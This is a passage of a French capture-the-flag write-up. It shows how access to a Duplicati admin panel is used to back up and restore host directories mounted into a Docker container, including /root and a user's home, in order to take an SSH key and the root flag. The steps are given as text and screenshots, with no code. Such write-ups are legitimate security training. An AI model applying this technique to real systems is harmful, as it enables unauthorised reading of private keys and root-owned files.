Maintenant que nous avons accès au **panneau d'administration de Duplicati**, nous allons créer une nouvelle sauvegarde avec pour objectif d'exfiltrer la **clé SSH**.

<figure><img src="../../../.gitbook/assets/{C581B276-030B-4F73-8D7F-FD97292E159D}.png" alt=""><figcaption></figcaption></figure>

**Analyse de la configuration Docker**\
En observant le fichier `docker-compose.yml`, nous constatons que les fichiers sont stockés sur le répertoire **source** du système hôte, monté dans le conteneur.

<figure><img src="../../../.gitbook/assets/{107BE729-A34A-4F6E-B0DB-91C479FB46A3}.png" alt="" width="541"><figcaption></figcaption></figure>

**Sélection du répertoire cible**\
Pour garantir l'accès aux fichiers sensibles, nous définissons la destination du **backup** sur ce répertoire en sélectionnant:

* **Dossier source** : `/source/home/marcus/`

<figure><img src="../../../.gitbook/assets/{05793313-D41C-4DBC-A0CA-DEC0A07890FE}.png" alt="" width="563"><figcaption></figcaption></figure>

* **Source Data:** `source/root/`

<figure><img src="../../../.gitbook/assets/{2D9AB280-A31A-4777-B3E3-FA09A52CFC4B}.png" alt=""><figcaption></figcaption></figure>

**Finalisation de la configuration**

* Enregistrer la configuration.

<figure><img src="../../../.gitbook/assets/{A0AEFD64-7E82-4546-A016-7CC67F8E0BF5}.png" alt=""><figcaption></figcaption></figure>

* Lancer la **sauvegarde** pour récupérer les fichiers ciblés.

<figure><img src="../../../.gitbook/assets/image (768).png" alt=""><figcaption></figcaption></figure>

### Extraction des fichiers sauvegardés

Après l'exécution de la **copie de sécurité**, trois archives ZIP sont générées.

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/{3FC97933-3DD0-4039-BDE0-6B62873924D3}.png" alt=""><figcaption></figcaption></figure></div>

* **Accès aux fichiers**
  * Une tentative d’ouverture directe des fichiers échoue en raison de restrictions d’accès.
  * Cependant, via **Duplicati**, nous utilisons l’option **Restore Files** pour récupérer le contenu.

<figure><img src="../../../.gitbook/assets/{02FC31AE-3131-47E1-9403-9CCBB58EA1FF}.png" alt=""><figcaption></figcaption></figure>

**Restauration et exfiltration**

* Extraction des fichiers du backup.

<figure><img src="../../../.gitbook/assets/{CD5A6CE4-10C7-4C87-AA56-90B2B3119F1F}.png" alt=""><figcaption></figcaption></figure>

Sélection du dossier **`/source/home/marcus/`** comme source de restauration.

<figure><img src="../../../.gitbook/assets/{AE27CF6D-8AC7-4CF2-BE09-04E27D1C2E4F}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{2243C849-3106-4083-B692-2F0EE5A311B6}.png" alt="" width="563"><figcaption></figcaption></figure>

### Flag root.txt :)

Après la restauration, nous explorons les fichiers et découvrons **`root.txt`** ! 🎉

<figure><img src="../../../.gitbook/assets/{BB28CC4D-9D4B-43E6-B897-344EE8FD4633}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{75183C58-54A6-43F6-9777-14AD6EFC0473}.png" alt="" width="524"><figcaption></figcaption></figure>
